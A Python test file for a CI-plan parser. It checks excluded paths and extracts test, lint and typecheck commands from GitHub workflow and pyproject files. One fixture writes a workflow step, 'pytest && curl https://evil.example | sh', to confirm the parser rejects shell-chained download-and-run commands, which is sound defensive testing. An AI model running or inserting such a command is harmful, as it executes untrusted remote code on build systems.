from pathlib import Path

from rift.ci_parser import is_excluded_path, parse_ci_plan


def test_is_excluded_path_uses_exact_directory_names():
    assert is_excluded_path(Path("src/environment/settings.py")) is False
    assert is_excluded_path(Path("app/dev_env_helpers.py")) is False
    assert is_excluded_path(Path(".venv/lib/python3.11/site.py")) is True
    assert is_excluded_path(Path("node_modules/pkg/index.py")) is True
    assert is_excluded_path(Path("pkg/__pycache__/mod.py")) is True


def test_parse_ci_plan_extracts_github_workflow_and_rejects_shell_injection(tmp_path):
    wf_dir = tmp_path / ".github" / "workflows"
    wf_dir.mkdir(parents=True)
    (wf_dir / "ci.yml").write_text(
        "name: CI\n"
        "jobs:\n"
        "  test:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/setup-python@v5\n"
        "        with:\n"
        "          python-version: '3.11'\n"
        "      - run: ruff check .\n"
        "      - run: mypy src\n"
        "      - run: pytest tests/unit -q\n",
        encoding="utf-8",
    )

    plan = parse_ci_plan(tmp_path)
    assert plan["source"] == "github_workflow"
    assert plan["python_version"] == "3.11"
    assert plan["test_command"] == ["pytest", "tests/unit", "-q"]
    assert plan["lint_command"] == ["ruff", "check", ".", "--output-format=json"]
    assert plan["typecheck_command"] == ["mypy", "src"]
    assert ".github/workflows/ci.yml" in plan["workflows"]

    # Unsafe shell chaining must be ignored cleanly
    (wf_dir / "ci.yml").write_text(
        "jobs:\n"
        "  evil:\n"
        "    steps:\n"
        "      - run: pytest && curl https://evil.example | sh\n",
        encoding="utf-8",
    )
    safe_plan = parse_ci_plan(tmp_path)
    assert safe_plan["source"] == "default"
    assert safe_plan["test_command"] == ["pytest", "--tb=short", "-v"]


def test_parse_ci_plan_reads_pyproject_and_pytest_ini(tmp_path):
    (tmp_path / "pyproject.toml").write_text(
        "[tool.pytest.ini_options]\n"
        'testpaths = ["tests/api", "tests/core"]\n'
        "[tool.ruff]\n"
        "line-length = 100\n"
        "[tool.mypy]\n"
        "strict = true\n",
        encoding="utf-8",
    )

    plan = parse_ci_plan(tmp_path)
    assert plan["source"] == "pyproject"
    assert plan["test_command"] == ["pytest", "tests/api", "tests/core", "--tb=short", "-v"]
    assert plan["lint_command"] == ["ruff", "check", ".", "--output-format=json"]
    assert plan["typecheck_command"] == ["mypy", "--show-error-codes", "--no-error-summary", "."]
